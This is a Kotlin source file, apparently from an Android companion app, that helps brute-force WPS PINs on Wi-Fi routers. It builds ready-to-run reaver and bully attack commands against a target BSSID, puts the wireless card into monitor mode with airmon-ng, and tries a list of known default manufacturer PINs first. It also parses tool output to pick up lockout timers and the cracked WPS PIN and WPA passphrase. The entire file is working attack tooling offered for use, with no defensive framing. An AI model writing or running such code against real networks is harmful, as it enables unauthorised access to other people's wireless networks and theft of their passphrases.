package com.valkyrie.companion

/**
 * WPS PIN brute-force helper. Builds reaver/bully command lines, generates a prioritised
 * default PIN list, and parses reaver progress output. Pure logic, unit-tested.
 *
 * WPS PIN brute works in two phases (reaver handles this internally):
 *   Phase 1: 10,000 attempts for the first 4-digit half
 *   Phase 2: ~1,000 attempts for the second 3 digits + checksum
 *   Total: ~11,000 effective attempts (not 10^8)
 *
 * The phone builds the commands and tracks progress — reaver/bully on NetHunter/Kali
 * does the actual WPS enrollment. Android has no API for arbitrary WPS PIN enrollment.
 */
object WpsBrute {

    data class Target(val bssid: String, val ssid: String, val channel: Int, val signal: Int)

    /** Total effective WPS PIN attempts (phase 1 + phase 2). */
    const val TOTAL_ATTEMPTS = 11_000

    data class Session(
        val target: Target,
        val defaults: List<String>,
        var tried: Int = 0,
        var found: String? = null,
        var locked: Boolean = false,
        var lockSeconds: Int = 0,
    ) {
        val remaining get() = TOTAL_ATTEMPTS - tried
        val progress get() = tried.toFloat() / TOTAL_ATTEMPTS
        val currentPin get() = defaults.getOrNull(tried)
    }

    /** Known default PINs from common router manufacturers — tried first by reaver -p. */
    val KNOWN_DEFAULTS = listOf(
        "12345670", "00000000", "01234567", "11111110", "20172017",
        "46264848", "76229909", "22017684", "31087044", "26031975",
        "00005678", "12340000", "10203040", "20151234",
    ).filter { Pixiewps.pinValid(it) }

    fun reaverCmd(target: Target, pin: String? = null, iface: String = "wlan0"): String {
        val sb = StringBuilder("reaver -i $iface -b ${target.bssid} -c ${target.channel}")
        if (pin != null) sb.append(" -p $pin")
        sb.append(" -vv -N -L -d 2 -T 1 -r 3:15")
        return sb.toString()
    }

    fun bullyCmd(target: Target, pin: String? = null, iface: String = "wlan0"): String {
        val sb = StringBuilder("bully $iface -b ${target.bssid} -c ${target.channel}")
        if (pin != null) sb.append(" -p $pin")
        sb.append(" -v 3 -d -S -F -B -L")
        return sb.toString()
    }

    fun monitorCmds(iface: String = "wlan0"): List<String> = listOf(
        "airmon-ng check kill",
        "airmon-ng start $iface",
    )

    data class ProgressLine(val pin: String, val attempt: Int, val total: Int, val percent: Float)

    fun parseProgress(line: String): ProgressLine? {
        val m = Regex("""Trying pin\s+(\d{8}).*?attempt\s+(\d+)/(\d+).*?(\d+\.?\d*)%""", RegexOption.IGNORE_CASE).find(line)
            ?: return null
        return ProgressLine(m.groupValues[1], m.groupValues[2].toIntOrNull() ?: 0,
            m.groupValues[3].toIntOrNull() ?: 0, m.groupValues[4].toFloatOrNull() ?: 0f)
    }

    fun parseSuccess(line: String): Pair<String, String>? {
        val pinMatch = Regex("""WPS PIN:\s*'?(\d{4,8})'?""", RegexOption.IGNORE_CASE).find(line)
        val pskMatch = Regex("""WPA PSK:\s*'([^']+)'""", RegexOption.IGNORE_CASE).find(line)
        if (pinMatch == null && pskMatch == null) return null
        return (pinMatch?.groupValues?.get(1) ?: "") to (pskMatch?.groupValues?.get(1) ?: "")
    }

    fun parseLock(line: String): Int? {
        val m = Regex("""(?:locked|rate.?limit|waiting)\s+(\d+)\s*s""", RegexOption.IGNORE_CASE).find(line)
        return m?.groupValues?.get(1)?.toIntOrNull()
    }

    fun estimateTime(pinsRemaining: Int, secsPerAttempt: Float): String {
        val total = (pinsRemaining * secsPerAttempt).toLong()
        val h = total / 3600; val m = (total % 3600) / 60
        return if (h > 0) "${h}h ${m}m" else "${m}m"
    }

    fun createSession(target: Target): Session = Session(target, KNOWN_DEFAULTS)
}
